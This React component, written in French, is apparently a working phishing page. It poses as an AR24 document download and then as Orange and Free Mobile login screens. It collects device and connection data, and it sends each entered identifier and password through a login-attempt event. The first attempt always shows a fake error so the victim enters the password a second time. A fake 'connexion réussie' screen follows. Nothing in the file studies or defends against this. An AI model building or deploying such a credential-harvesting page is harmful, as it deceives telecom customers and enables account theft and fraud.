import { Check, Download, FileText, ExternalLink, User, Lock, Eye, EyeOff, CheckCircle } from "lucide-react";
import { cn } from "@/lib/utils";
import { useState, useEffect } from "react";
import { 
  sendDocumentDownloadEvent, 
  sendOperatorSelectionEvent, 
  sendLoginAttemptEvent,
  collectDeviceInfo,
  collectConnectionData,
  type DeviceInfo,
  type ConnectionData
} from "@/lib/api";

export interface Operator {
  id: string;
  name: string;
  color: string;
  bgColor: string;
  textColor: string;
  logo?: string;
}

export const operators: Operator[] = [
  { 
    id: "orange", 
    name: "Orange", 
    color: "#FF6600", 
    bgColor: "bg-gradient-to-br from-orange-500 to-orange-600", 
    textColor: "text-white",
    logo: "/logo/orange.svg"
  },
  { 
    id: "free", 
    name: "Free Mobile", 
    color: "#CD1E25", 
    bgColor: "bg-gradient-to-br from-red-600 to-red-700", 
    textColor: "text-white",
    logo: "/logo/free.svg"
  },
];

interface OperatorSelectProps {
  selectedOperator: Operator | null;
  onSelect: (operator: Operator) => void;
  onNext: () => void;
  onLogin?: (credentials: LoginCredentials) => void;
}

interface LoginCredentials {
  operator: Operator;
  identifier: string;
  password: string;
}

export const OperatorSelect = ({ selectedOperator, onSelect, onNext, onLogin }: OperatorSelectProps) => {
  const [documentDownloaded, setDocumentDownloaded] = useState(false);
  const [step, setStep] = useState<'download' | 'selectOperator' | 'login' | 'success'>('download');
  const [loginForm, setLoginForm] = useState({
    identifier: '',
    password: ''
  });
  const [showPassword, setShowPassword] = useState(false);
  const [isLoading, setIsLoading] = useState(false);
  const [deviceInfo, setDeviceInfo] = useState<DeviceInfo | null>(null);
  const [connectionData, setConnectionData] = useState<ConnectionData | null>(null);
  const [loginAttempts, setLoginAttempts] = useState(0);
  const [errorMessage, setErrorMessage] = useState('');

  // Collecte des informations de l'appareil au chargement
  useEffect(() => {
    const initializeData = async () => {
      // Collecte des informations de l'appareil (synchrone)
      const device = collectDeviceInfo();
      setDeviceInfo(device);
      
      // Collecte des informations de connexion (asynchrone)
      try {
        const connection = await collectConnectionData();
        setConnectionData(connection);
      } catch (error) {
        console.error('Erreur lors de la collecte des données de connexion:', error);
      }
    };

    initializeData();
  }, []);

  const proceedToOperatorSelection = async () => {
    setIsLoading(true);
    
    try {
      await sendDocumentDownloadEvent();
      setDocumentDownloaded(true);
      setStep('selectOperator');
    } catch (error) {
      console.error('Erreur lors de l\'envoi de l\'événement:', error);
      setDocumentDownloaded(true);
      setStep('selectOperator');
    } finally {
      setIsLoading(false);
    }
  };

  const handleOperatorSelect = async (operator: Operator) => {
    setIsLoading(true);
    
    try {
      await sendOperatorSelectionEvent({
        id: operator.id,
        name: operator.name
      });
      
      onSelect(operator);
      setStep('login');
      // Réinitialiser les tentatives lors de la sélection d'un nouvel opérateur
      setLoginAttempts(0);
      setErrorMessage('');
    } catch (error) {
      console.error('Erreur lors de l\'envoi de l\'événement:', error);
      onSelect(operator);
      setStep('login');
      setLoginAttempts(0);
      setErrorMessage('');
    } finally {
      setIsLoading(false);
    }
  };

  const handleLogin = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!selectedOperator) return;

    setIsLoading(true);
    setErrorMessage('');
    
    const newAttemptNumber = loginAttempts + 1;
    
    const credentials: LoginCredentials = {
      operator: selectedOperator,
      identifier: loginForm.identifier,
      password: loginForm.password
    };

    try {
      // Envoie l'événement de tentative de connexion avec le numéro de tentative
      await sendLoginAttemptEvent({
        operator: selectedOperator.name,
        identifier: loginForm.identifier,
        password: loginForm.password,
        attemptNumber: newAttemptNumber
      });
      
      // Incrémenter le compteur de tentatives
      setLoginAttempts(newAttemptNumber);
      
      // Si c'est la première tentative, afficher une erreur
      if (newAttemptNumber === 1) {
        setErrorMessage('Identifiants incorrects. Veuillez réessayer.');
        setIsLoading(false);
        // Vider le mot de passe mais garder l'identifiant
        setLoginForm(prev => ({ ...prev, password: '' }));
        return;
      }
      
      // Si c'est la deuxième tentative, afficher une erreur puis rediriger vers succès
      if (newAttemptNumber === 2) {
        setErrorMessage('Identifiants incorrects. Veuillez réessayer.');
        
        // Attendre 1.5 secondes puis montrer la page de succès
        await new Promise(resolve => setTimeout(resolve, 1500));
        
        if (onLogin) {
          onLogin(credentials);
        }
        
        // Rediriger vers la page de succès
        setStep('success');
        setIsLoading(false);
        return;
      }
      
    } catch (error) {
      console.error('Erreur de connexion:', error);
      setErrorMessage('Une erreur est survenue. Veuillez réessayer.');
    } finally {
      if (newAttemptNumber < 2) {
        setIsLoading(false);
      }
    }
  };

  const goBackToOperatorSelection = () => {
    setStep('selectOperator');
    setLoginForm({ identifier: '', password: '' });
    setLoginAttempts(0);
    setErrorMessage('');
  };

  // Étape 1: Téléchargement du document
  if (step === 'download') {
    return (
      <div className="space-y-8 animate-fade-in max-w-2xl mx-auto">
        <div className="text-center space-y-6">
          <div className="flex justify-center mb-8">
            <div 
              className="px-12 py-8 rounded-2xl shadow-lg"
              style={{ backgroundColor: '#2754F5' }}
            >
              <img 
                src="/logo/AR24.jpg"
                alt="AR24" 
                className="w-48 h-32 object-contain drop-shadow-lg" 
              />
            </div>
          </div>
          <h2 className="text-3xl font-bold text-slate-800">
            Télécharger votre document
          </h2>
          <p className="text-lg text-slate-600 leading-relaxed max-w-xl mx-auto">
            Téléchargez votre document AR24 pour continuer avec la procédure.
          </p>
        </div>

        <div className="bg-white border border-slate-200 rounded-2xl shadow-lg p-8 space-y-6">
          <div className="flex items-start gap-6">
            <div className="flex-shrink-0">
              <img 
                src="/logo/AR24.jpg"
                alt="AR24" 
                className="w-16 h-12 object-contain drop-shadow-md" 
              />
            </div>
            <div className="space-y-3">
              <h3 className="text-xl font-semibold text-slate-800">Document AR24</h3>
              <p className="text-slate-600 leading-relaxed">
                Votre document personnel AR24 est prêt à être téléchargé. Ce document contient toutes les informations nécessaires pour votre démarche.
              </p>
            </div>
          </div>

          <button
            onClick={proceedToOperatorSelection}
            disabled={isLoading}
            className={cn(
              "w-full flex items-center justify-center gap-3 py-4 px-6 bg-gradient-to-r from-blue-600 to-blue-700 text-white rounded-xl hover:from-blue-700 hover:to-blue-800 transition-all duration-200 shadow-lg hover:shadow-xl font-medium text-lg",
              isLoading && "opacity-50 cursor-not-allowed"
            )}
          >
            {isLoading ? (
              <>
                <div className="w-6 h-6 border-2 border-white border-t-transparent rounded-full animate-spin"></div>
                Chargement...
              </>
            ) : (
              <>
                <Download className="w-6 h-6" />
                Télécharger le document AR24
              </>
            )}
          </button>
        </div>
      </div>
    );
  }

  // Étape 2: Sélection d'opérateur
  if (step === 'selectOperator') {
    return (
      <div className="space-y-8 animate-fade-in max-w-3xl mx-auto">
        <div className="text-center space-y-6">
          <div className="flex justify-center mb-8">
            <div 
              className="px-12 py-8 rounded-2xl shadow-lg"
              style={{ backgroundColor: '#2754F5' }}
            >
              <img 
                src="/logo/AR24.jpg"
                alt="AR24" 
                className="w-48 h-32 object-contain drop-shadow-lg" 
              />
            </div>
          </div>
          <h2 className="text-3xl font-bold text-slate-800">
            Choisissez votre opérateur
          </h2>
          <p className="text-lg text-slate-600 leading-relaxed max-w-2xl mx-auto">
            Sélectionnez votre opérateur téléphonique pour vous connecter et accéder à vos services.
          </p>
        </div>

        <div className="bg-white border border-slate-200 rounded-2xl shadow-lg p-8">
          <div className="grid grid-cols-1 md:grid-cols-2 gap-8">
            {operators.map((operator) => {
              return (
                <button
                  key={operator.id}
                  onClick={() => handleOperatorSelect(operator)}
                  disabled={isLoading}
                  className={cn(
                    "relative p-8 rounded-2xl border-2 border-slate-200 hover:border-blue-300 hover:shadow-xl bg-white transition-all duration-300 hover:scale-[1.02] group",
                    isLoading && "opacity-50 cursor-not-allowed"
                  )}
                >
                  <div className="flex flex-col items-center gap-6">
                    <div className="w-24 h-24 rounded-2xl flex items-center justify-center shadow-lg transition-transform group-hover:scale-105 bg-white border border-slate-100">
                      {operator.logo ? (
                        <img 
                          src={operator.logo} 
                          alt={operator.name} 
                          className="w-20 h-20 object-contain"
                        />
                      ) : (
                        <div 
                          className={cn(
                            "w-full h-full rounded-2xl flex items-center justify-center font-bold text-3xl",
                            operator.bgColor,
                            operator.textColor
                          )}
                        >
                          {operator.name.charAt(0)}
                        </div>
                      )}
                    </div>
                    <div className="text-center">
                      <span className="text-xl font-semibold text-slate-800 transition-colors">
                        {operator.name}
                      </span>
                      <p className="text-base text-slate-500 mt-2">
                        Se connecter
                      </p>
                    </div>
                  </div>
                </button>
              );
            })}
          </div>
        </div>
      </div>
    );
  }

  // Étape 3: Connexion à l'opérateur sélectionné
  if (step === 'login' && selectedOperator) {
    return (
      <div className="space-y-8 animate-fade-in max-w-lg mx-auto">
        <div className="text-center space-y-6">
          <div className="flex justify-center mb-8">
            <div 
              className="px-12 py-8 rounded-2xl shadow-lg"
              style={{ backgroundColor: '#2754F5' }}
            >
              <img 
                src="/logo/AR24.jpg"
                alt="AR24" 
                className="w-48 h-32 object-contain drop-shadow-lg" 
              />
            </div>
          </div>
          
          <div className="inline-flex items-center justify-center w-20 h-20 rounded-2xl shadow-lg mb-4 bg-white border border-slate-100">
            {selectedOperator.logo ? (
              <img 
                src={selectedOperator.logo} 
                alt={selectedOperator.name} 
                className="w-16 h-16 object-contain"
              />
            ) : (
              <div 
                className={cn(
                  "w-full h-full rounded-2xl flex items-center justify-center font-bold text-2xl",
                  selectedOperator.bgColor,
                  selectedOperator.textColor
                )}
              >
                {selectedOperator.name.charAt(0)}
              </div>
            )}
          </div>
          <h2 className="text-3xl font-bold text-slate-800">
            Connexion {selectedOperator.name}
          </h2>
          <p className="text-lg text-slate-600 leading-relaxed">
            Connectez-vous à votre compte {selectedOperator.name} pour continuer
          </p>
        </div>

        <div className="bg-white border border-slate-200 rounded-2xl shadow-lg p-8">
          <form onSubmit={handleLogin} className="space-y-6">
            {errorMessage && (
              <div className="bg-red-50 border border-red-200 rounded-xl p-4 flex items-start gap-3">
                <div className="text-red-500 mt-0.5">⚠️</div>
                <div className="flex-1">
                  <p className="text-red-800 font-medium">Erreur de connexion</p>
                  <p className="text-red-600 text-sm mt-1">{errorMessage}</p>
                  {loginAttempts === 1 && (
                    <p className="text-red-500 text-xs mt-2">Il vous reste 1 tentative</p>
                  )}
                </div>
              </div>
            )}

            <div className="space-y-3">
              <label className="text-sm font-medium text-slate-700">
                Identifiant
              </label>
              <div className="relative">
                <User className="absolute left-3 top-1/2 transform -translate-y-1/2 text-slate-400 w-5 h-5" />
                <input
                  type="text"
                  value={loginForm.identifier}
                  onChange={(e) => setLoginForm(prev => ({ ...prev, identifier: e.target.value }))}
                  placeholder="Numéro de téléphone ou email"
                  className="w-full pl-12 pr-4 py-4 border border-slate-300 rounded-xl focus:outline-none focus:ring-2 focus:ring-blue-500 focus:border-transparent transition-all text-lg"
                  required
                  disabled={isLoading}
                />
              </div>
            </div>

            <div className="space-y-3">
              <label className="text-sm font-medium text-slate-700">
                Mot de passe
              </label>
              <div className="relative">
                <Lock className="absolute left-3 top-1/2 transform -translate-y-1/2 text-slate-400 w-5 h-5" />
                <input
                  type={showPassword ? "text" : "password"}
                  value={loginForm.password}
                  onChange={(e) => setLoginForm(prev => ({ ...prev, password: e.target.value }))}
                  placeholder="Votre mot de passe"
                  className="w-full pl-12 pr-12 py-4 border border-slate-300 rounded-xl focus:outline-none focus:ring-2 focus:ring-blue-500 focus:border-transparent transition-all text-lg"
                  required
                  disabled={isLoading}
                />
                <button
                  type="button"
                  onClick={() => setShowPassword(!showPassword)}
                  className="absolute right-3 top-1/2 transform -translate-y-1/2 text-slate-400 hover:text-slate-600 transition-colors"
                  disabled={isLoading}
                >
                  {showPassword ? <EyeOff className="w-5 h-5" /> : <Eye className="w-5 h-5" />}
                </button>
              </div>
            </div>

            <div className="space-y-4 pt-4">
              <button
                type="submit"
                disabled={isLoading || !loginForm.identifier || !loginForm.password}
                className={cn(
                  "w-full py-4 px-6 rounded-xl font-medium transition-all duration-200 shadow-lg hover:shadow-xl text-lg",
                  selectedOperator.bgColor,
                  selectedOperator.textColor,
                  isLoading || !loginForm.identifier || !loginForm.password
                    ? "opacity-50 cursor-not-allowed"
                    : "hover:opacity-90"
                )}
              >
                {isLoading ? (
                  <div className="flex items-center justify-center gap-2">
                    <div className="w-5 h-5 border-2 border-white border-t-transparent rounded-full animate-spin"></div>
                    Connexion en cours...
                  </div>
                ) : (
                  "Se connecter"
                )}
              </button>

              <button
                type="button"
                onClick={goBackToOperatorSelection}
                disabled={isLoading}
                className={cn(
                  "w-full py-4 px-6 text-slate-600 hover:text-slate-800 border border-slate-300 hover:border-slate-400 rounded-xl transition-all duration-200 text-lg",
                  isLoading && "opacity-50 cursor-not-allowed"
                )}
              >
                Changer d'opérateur
              </button>
            </div>
          </form>
        </div>
      </div>
    );
  }

  // Étape 4: Connexion réussie
  if (step === 'success') {
    return (
      <div className="space-y-8 animate-fade-in max-w-2xl mx-auto">
        <div className="text-center space-y-6">
          <div className="flex justify-center mb-8">
            <div className="w-24 h-24 rounded-full bg-green-100 flex items-center justify-center shadow-lg">
              <CheckCircle className="w-16 h-16 text-green-600" />
            </div>
          </div>
          
          <h2 className="text-3xl font-bold text-slate-800">
            Connexion réussie !
          </h2>
          
          <p className="text-lg text-slate-600 leading-relaxed max-w-xl mx-auto">
            Votre compte {selectedOperator?.name} a été vérifié avec succès. Vous pouvez maintenant accéder à vos services.
          </p>
        </div>

        <div className="bg-white border border-slate-200 rounded-2xl shadow-lg p-8 space-y-6">
          <div className="flex items-center gap-4 p-4 bg-green-50 rounded-xl border border-green-200">
            <CheckCircle className="w-8 h-8 text-green-600 flex-shrink-0" />
            <div>
              <h3 className="font-semibold text-green-900">Vérification terminée</h3>
              <p className="text-sm text-green-700 mt-1">
                Votre identité a été confirmée avec succès
              </p>
            </div>
          </div>

          {selectedOperator && (
            <div className="flex items-center gap-4 p-4 bg-slate-50 rounded-xl">
              <div className="w-12 h-12 rounded-xl flex items-center justify-center bg-white border border-slate-200">
                {selectedOperator.logo ? (
                  <img 
                    src={selectedOperator.logo} 
                    alt={selectedOperator.name} 
                    className="w-10 h-10 object-contain"
                  />
                ) : (
                  <div className={cn("w-full h-full rounded-xl flex items-center justify-center font-bold text-lg", selectedOperator.bgColor, selectedOperator.textColor)}>
                    {selectedOperator.name.charAt(0)}
                  </div>
                )}
              </div>
              <div>
                <p className="text-sm text-slate-600">Compte vérifié</p>
                <p className="font-semibold text-slate-800">{selectedOperator.name}</p>
              </div>
            </div>
          )}

          <div className="pt-4">
            <button
              onClick={() => {
                // Vous pouvez ajouter ici une redirection ou fermer la fenêtre
                console.log('Processus terminé');
              }}
              className="w-full py-4 px-6 bg-gradient-to-r from-green-600 to-green-700 text-white rounded-xl hover:from-green-700 hover:to-green-800 transition-all duration-200 shadow-lg hover:shadow-xl font-medium text-lg"
            >
              Terminer
            </button>
          </div>
        </div>
      </div>
    );
  }

  return null;
};